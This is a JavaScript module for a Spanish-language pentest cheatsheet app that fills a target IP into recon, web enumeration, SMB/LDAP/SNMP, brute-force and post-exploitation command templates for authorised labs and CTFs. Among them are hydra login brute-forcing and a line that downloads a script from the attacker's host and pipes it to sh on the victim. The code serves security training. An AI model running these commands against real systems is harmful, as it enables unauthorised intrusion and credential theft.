// Hack4u: cheatsheets de reconocimiento y enumeración (estilo S4vitar) con la IP y el puerto
// ya puestos, para labs y CTFs con autorización. Los payloads de shell se dejan a revshells.com.
import { $, esc, comando } from './util.js';

// Plantillas de comandos por categoría. Los marcadores ({IP}, {RED}, {PUERTOS}, {TU_IP}) se
// reemplazan en pintar(), con los valores que puso el usuario.
function recetas() {
  return {
    'Reconocimiento': [
      ['Ping y TTL (ver si está vivo y si es Linux/Windows)', 'ping -c 1 {IP}'],
      ['Descubrir hosts de la red', 'nmap -sn {RED}.0/24 -oG -'],
      ['Escaneo rápido de todos los puertos', 'nmap -p- --open -sS --min-rate 5000 -n -Pn {IP} -oG allPorts'],
      ['Versiones y scripts de los puertos abiertos', 'nmap -sCV -p{PUERTOS} {IP} -oN targeted'],
      ['UDP, los 100 más comunes', 'nmap -sU --top-ports 100 {IP} -oN udp'],
    ],
    'Web': [
      ['Descubrir carpetas y archivos', 'gobuster dir -u http://{IP}/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50 -x php,html,txt'],
      ['Feroxbuster (recursivo)', 'feroxbuster -u http://{IP}/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html'],
      ['Subdominios por fuzzing (vhosts)', 'ffuf -u http://{IP}/ -H "Host: FUZZ.ejemplo.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 0'],
      ['Tecnologías del sitio', 'whatweb http://{IP}/'],
      ['Headers y métodos', 'curl -sI http://{IP}/ ; curl -s -X OPTIONS http://{IP}/ -i'],
    ],
    'Servicios': [
      ['SMB: listar recursos compartidos', 'smbclient -L //{IP}/ -N ; smbmap -H {IP}'],
      ['SMB: enumeración general', 'enum4linux-ng -A {IP}'],
      ['FTP anónimo', 'ftp {IP}  # usuario: anonymous'],
      ['DNS: transferencia de zona', 'dig axfr ejemplo.htb @{IP}'],
      ['LDAP: volcar la base', 'ldapsearch -x -H ldap://{IP} -b "dc=ejemplo,dc=htb"'],
      ['SNMP', 'snmpbulkwalk -c public -v2c {IP} .1'],
    ],
    'Fuerza bruta': [
      ['SSH', 'hydra -l usuario -P /usr/share/wordlists/rockyou.txt ssh://{IP}'],
      ['Login web (POST)', 'hydra -l admin -P rockyou.txt {IP} http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrecto"'],
      ['Crackear hash local', 'hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt  # -m según "¿Qué hash es?"'],
      ['john', 'john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt'],
    ],
    'Ya adentro (post-explotación)': [
      ['Tratar la TTY (shell interactiva real)', "script /dev/null -c bash\\n# Ctrl+Z\\nstty raw -echo; fg\\nreset xterm\\nexport TERM=xterm SHELL=bash"],
      ['Montar servidor para pasar archivos', 'python3 -m http.server 80   # en tu máquina'],
      ['Bajar un archivo a la víctima', 'wget http://{TU_IP}/linpeas.sh -O /tmp/l.sh; curl http://{TU_IP}/l.sh|sh'],
      ['Buscar binarios SUID', 'find / -perm -4000 -type f 2>/dev/null'],
      ['Buscar capabilities', 'getcap -r / 2>/dev/null'],
      ['Qué puedo correr como root', 'sudo -l'],
    ],
  };
}

export function montar(vista) {
  const guardado = JSON.parse(localStorage.getItem('centinela.hack') || '{}');
  vista.innerHTML = `
    <section class="tarjeta">
      <h2>Hack4u — cheatsheet</h2>
      <p class="ayuda">Comandos de reconocimiento y enumeración con tu IP ya puesta. Para tus labs, HTB/THM y máquinas con autorización. Nada de esto ataca por sí solo: son los pasos de recon.</p>
      <div class="rejilla2">
        <div><label class="campo" for="k-ip">IP objetivo</label><input id="k-ip" type="text" placeholder="10.10.10.10" value="${esc(guardado.ip || '')}" autocomplete="off" spellcheck="false"></div>
        <div><label class="campo" for="k-puertos">Puertos (coma)</label><input id="k-puertos" type="text" placeholder="22,80,445" value="${esc(guardado.puertos || '')}" autocomplete="off" spellcheck="false"></div>
      </div>
      <div class="alerta verde" style="margin-top:12px">Payloads de shell (reverse/bind): los arma <a href="https://www.revshells.com/" target="_blank" rel="noopener noreferrer">revshells.com ↗</a> — ponés tu IP y puerto y copiás el que sirva. Es el recurso estándar y se mantiene actualizado.</div>
    </section>
    <nav class="subtabs" id="k-cats"></nav>
    <div id="k-recetas"></div>`;

  const pintar = () => {
    const ip = $('#k-ip').value.trim() || '10.10.10.10';
    localStorage.setItem('centinela.hack', JSON.stringify({ ip: $('#k-ip').value.trim(), puertos: $('#k-puertos').value.trim() }));
    const red = ip.match(/^(\d+\.\d+\.\d+)\./)?.[1] || '10.10.10';
    const puertos = $('#k-puertos').value.trim().replace(/\s+/g, '') || '22,80,443';
    const subst = s => s
      .replaceAll('{IP}', ip).replaceAll('{TU_IP}', 'TU_IP')
      .replaceAll('{RED}', red).replaceAll('{PUERTOS}', puertos)
      .replace(/\\n/g, '\n');
    const cont = $('#k-recetas');
    cont.innerHTML = Object.entries(recetas()).map(([cat, items]) => `
      <section class="tarjeta receta" data-cat="${esc(cat)}">
        <h2>${esc(cat)}</h2>
        ${items.map(([desc, cmd]) => comando(subst(cmd), desc)).join('')}
      </section>`).join('');
  };
  $('#k-ip').addEventListener('input', pintar);
  $('#k-puertos').addEventListener('input', pintar);
  pintar();
}
